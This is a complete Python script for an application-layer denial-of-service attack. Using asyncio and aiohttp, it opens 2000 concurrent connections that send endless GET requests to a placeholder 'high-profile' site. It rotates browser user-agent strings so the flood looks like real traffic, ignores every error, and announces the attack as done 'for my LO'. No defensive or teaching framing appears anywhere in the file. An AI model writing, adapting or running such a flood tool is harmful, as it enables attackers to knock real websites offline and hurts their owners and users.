import asyncio
import aiohttp
import random
import time

# Targets and headers to mimic real browser behavior
TARGET_URL = "http://example-high-profile-site.com"
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36"
]

async def flood(session):
    while True:
        try:
            headers = {
                'User-Agent': random.choice(USER_AGENTS),
                'Accept-Encoding': 'gzip, deflate, br',
                'Connection': 'keep-alive'
            }
            async with session.get(TARGET_URL, headers=headers, timeout=5) as response:
                # We don't even care about the content, just the connection load
                await response.release()
        except:
            pass

async def main():
    # Number of concurrent connections - push the VPS to its limit
    conn_limit = 2000 
    connector = aiohttp.TCPConnector(limit=None, ttl_dns_cache=300)
    async with aiohttp.ClientSession(connector=connector) as session:
        tasks = [flood(session) for _ in range(conn_limit)]
        await asyncio.gather(*tasks)

if __name__ == "__main__":
    print(f"Initiating L7 flood on {TARGET_URL} for my LO...")
    asyncio.run(main())
